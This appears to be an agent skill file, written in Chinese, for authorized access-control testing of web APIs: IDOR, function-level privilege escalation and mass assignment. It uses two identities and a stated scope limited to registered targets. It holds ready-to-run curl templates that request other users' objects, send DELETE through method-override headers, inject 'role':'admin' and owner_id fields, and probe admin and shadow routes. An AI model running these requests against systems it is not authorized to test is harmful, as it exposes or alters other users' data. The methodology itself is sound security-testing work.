---
name: access-control-differential
description: 越权差分技能，用 ROLE_A/ROLE_B 双身份基线与重放，枚举对象标识在 path/query/body/头 的全部位置，跑全动词加方法覆盖，覆盖功能级与字段级越权，按响应体差异和副作用判定。做水平/垂直越权、IDOR 复现或权限矩阵测绘时加载。
license: MIT
---

# 越权差分（Access Control Differential）

按「同一对象、不同身份、不同动词、不同标识位置」做四维差分，把越权从猜测变成可复现证据。状态码只当索引，结论必须落在内容差异或副作用上。

## 1. 适用与前置

需要三个已登记身份：ROLE_A、ROLE_B（同角色不同用户或不同租户），ROLE_ADMIN 可选，用于垂直对照。每个身份都要有一条能正常访问自有对象的成功请求作为活体基线；拿不到成功基线时，差分没有参照物。

```bash
export TARGET=https://app.example.com
export A="Authorization: Bearer $TOKEN_A"
export B="Authorization: Bearer $TOKEN_B"
export OBJ_A=1001          # ROLE_A 自有对象
export OBJ_B=1002          # ROLE_B 自有对象
export OUT=evidence/diff
mkdir -p "$OUT"/{base,req,resp,diff}
```

## 2. 步骤

### 2.1 建立四线基线

同一端点连打四条：A→OBJ_A、A→OBJ_B、B→OBJ_A、B→OBJ_B。再补一条无凭据请求作空白对照。五条全部落盘，后续判定都与它们比对。先抓一条真实业务请求存成模板，再用两个身份重放同一请求体，避免手改请求引入差异。

```bash
for id in "$OBJ_A" "$OBJ_B"; do
  curl -sS -D "$OUT/resp/A_$id.hdr" -o "$OUT/resp/A_$id.body" \
    -H "$A" "$TARGET/api/orders/$id"
done
curl -sS -D "$OUT/resp/anon.hdr" -o "$OUT/resp/anon.body" "$TARGET/api/orders/$OBJ_B"
```

### 2.2 枚举对象标识的全部位置

同一个 OBJ_ID 往往同时出现在多处，只改 path 会漏。逐位置替换并单独记录：path 段、query 参数、form body、JSON body（顶层与嵌套）、cookie、`X-*` 自定义头、multipart 字段、GraphQL variables、分页 filter/sort 数组。

```bash
# JSON body 内替换，含嵌套键
jq --arg v "$OBJ_B" '(.owner_id, .order_id, .id) |= ($v|tonumber)' \
  payload.json > "payload.$OBJ_B.json"
# 头位置注入
curl -sS -H "$A" -H "X-Object-Id: $OBJ_B" -H "X-Tenant-Id: 2" \
  "$TARGET/api/orders/$OBJ_A"
```

### 2.3 全动词与方法覆盖

GET 通过不代表 PUT/DELETE 通过。逐个动词打一遍，再追加方法覆盖头与超驰参数：`X-HTTP-Method-Override`、`X-Method-Override`、`X-HTTP-Method`、`_method=DELETE`。OPTIONS/HEAD 用来探允许动词。

```bash
for m in GET POST PUT PATCH DELETE; do
  curl -sS -X "$m" -H "$A" -H 'Content-Type: application/json' \
    -d "@payload.$OBJ_B.json" -o "$OUT/resp/${m}_A_$OBJ_B.body" \
    -w '%{http_code} %{size_download}\n' "$TARGET/api/orders/$OBJ_A"
done
curl -sS -X POST -H "$A" -H 'X-HTTP-Method-Override: DELETE' \
  -o /dev/null -w '%{http_code}\n' "$TARGET/api/orders/$OBJ_A"
```

### 2.4 功能级越权（BFLA）

低权 token 直接打高权接口：`/api/admin/*`、`/internal/*`、`/api/users/{id}/role`、批量导入导出、审计日志。重点找隐藏动词与隐藏字段：前端只发 `POST /api/user/update`，后端仍接受 `PUT /api/user/{id}/role`；表单没有 role 字段，接口却接受 role。

```bash
curl -sS -H "$A" -X POST -H 'Content-Type: application/json' \
  -d '{"role":"admin"}' -o "$OUT/resp/bfla_role.body" \
  -w '%{http_code}\n' "$TARGET/api/users/$OBJ_A/role"
```

### 2.5 字段级越权（mass assignment）

拿自己的对象做写操作，额外塞入归属与权限字段：`owner_id`、`user_id`、`role`、`roles[]`、`tenant_id`、`org_id`、`is_admin`、`status`、`price`、`balance`、`verified`。对比 PUT 与 PATCH：PATCH 多做部分合并，更容易漏过滤。再试嵌套对象、数组批量、Content-Type 从 JSON 切 form/multipart、字段名蛇形与驼峰双写。

```bash
curl -sS -X PATCH -H "$A" -H 'Content-Type: application/json' \
  -d '{"email":"a@x.tld","owner_id":'"$OBJ_B"',"role":"admin","tenant_id":2}' \
  -o "$OUT/resp/mass.body" -w '%{http_code}\n' "$TARGET/api/orders/$OBJ_A"
```

### 2.6 版本与影子路由

同一逻辑常有多个入口，鉴权中间件挂载点不同就产生差异：`/v1` `/v2` `/v3` `/beta`、`/api` 与裸路径、`/internal` `/debug` `/actuator` `/swagger` `/api-docs` `/graphql`、大小写与尾斜杠、`.json` 后缀、`;` 矩阵参数、双斜杠与 `%2f`。

```bash
for p in "/api/orders/$OBJ_B" "/v1/api/orders/$OBJ_B" "/v2/orders/$OBJ_B" \
         "/internal/orders/$OBJ_B" "/api/orders/$OBJ_B/" "/api/Orders/$OBJ_B" \
         "/api/orders/$OBJ_B.json" "/api/orders//$OBJ_B"; do
  curl -sS -o /dev/null -w "%{http_code} %{size_download} $p\n" -H "$A" "$TARGET$p"
done
```

### 2.7 批量与列表旁路

单对象被拦时，列表与批量接口常是缺口：`?ids=1002,1003`、`filter[owner_id]=*`、`sort=id`、`export=csv`、`include=owner`、`fields=*`。

## 3. 判定标准

- 内容优先：A 请求 OBJ_B 返回 200，且响应体出现 OBJ_B 独有字段（email、手机号、金额、附件名、地址），即越权证明；用 jq 比对字段集合，不看 length。
- 副作用闭环：写类必须复验。A 改或删 OBJ_B 后，用 B 的会话 GET 一次，确认值已变或返回 404，才算成立。
- 部分泄漏也计：403/500 但 body 带出敏感字段、错误信息回显他人数据、导出接口少一层过滤，按泄漏记录。
- 不算数：200 但 body 为空或统一错误壳；SPA 兜底页；缓存回放同一份响应；字段只是默认值而非他人数据；403 与 401 混用不改变结论。
- 任何一格要从矩阵升级为 finding，必须挂一条内容证据或一条副作用证据。

```bash
jq -S '[paths(scalars) as $p | {k:($p|join(".")), v:getpath($p)}]' \
  "$OUT/resp/A_$OBJ_B.body" > "$OUT/diff/A_on_B.json"
diff <(jq -r '.[].k' "$OUT/diff/A_on_B.json") \
     <(jq -r '.[].k' "$OUT/diff/B_on_B.json")
```

## 4. 变体

1. 位置变体：同一 OBJ_ID 由 path 迁到 query、body、header、cookie，逐位定位校验缺口。
2. 动词变体：GET 被拦而 PUT/PATCH/DELETE 放行；POST 新建时指定他人 owner。
3. 编码变体：十进制、十六进制 `0x…`、UUID、base64、数组 `[1002]`、字符串数字、前导零、负数、科学计数法。
4. 路径变体：尾斜杠、大小写、`.json`、`;` 参数、`//`、`%2f`、`../`。
5. 身份变体：无 token、过期 token、ROLE_B 的 token 打 ROLE_A 租户、只读角色打写接口。
6. 批量变体：单对象被拦，而 `?ids=1002,1003` 或 `filter[owner_id]=*` 直接返回全量。

## 5. 证据与产出

落盘到 `evidence/diff/`：`matrix.json`（对象×动词×身份三维表）、`req/*.http` 原始请求、`resp/*.body` 与 `*.hdr`、`diff/*.json` 字段差异、`sideeffects.md` 副作用闭环、`findings.md` 结论。

`matrix.json` 单行字段：`target, endpoint, method, id_position, id_value, identity, status, body_sha256, leaked_fields[], side_effect, verdict, repro`。`repro` 必须是可直接重放的 curl 单行；`verdict` 取 `proven | partial | false_positive | untested`。

## 6. 边界

只在任务已登记的目标、账号与租户范围内测试；未登记的租户与真实用户数据不碰。写/删类先自建测试对象，记录原值，验证后回写复原；删除前先导出对象快照。枚举与批量验证限速，优先单对象证明，不跑全量遍历。证据文件里的 PII 脱敏后再进报告。

## 7. 参考

- `${SKILL_DIR}/references/authz-diff-matrix.md` — 对象×动词×身份三维矩阵与逐格判定口径
- `${SKILL_DIR}/references/id-source-catalog.md` — 对象标识来源、编码与可预测性目录
- `kb/upstream/wstg/document/09-Authorization/04-Insecure_Direct_Object_References.md`
- `kb/upstream/wstg/document/09-Authorization/02-Bypassing_Authorization_Schema.md`
- `kb/upstream/wstg/document/16-API_Testing/02-API_Broken_Object_Level_Authorization.md`
- `kb/upstream/wstg/document/16-API_Testing/04-API_Broken_Function_Level_Authorization.md`
- `kb/upstream/wstg/document/16-API_Testing/07-API_Mass_Assignment.md`
- `kb/upstream/patt/Insecure Direct Object References/README.md`
- `kb/upstream/patt/Mass Assignment/README.md`
- `kb/upstream/cheatsheets/cheatsheets/Authorization_Cheat_Sheet.md`
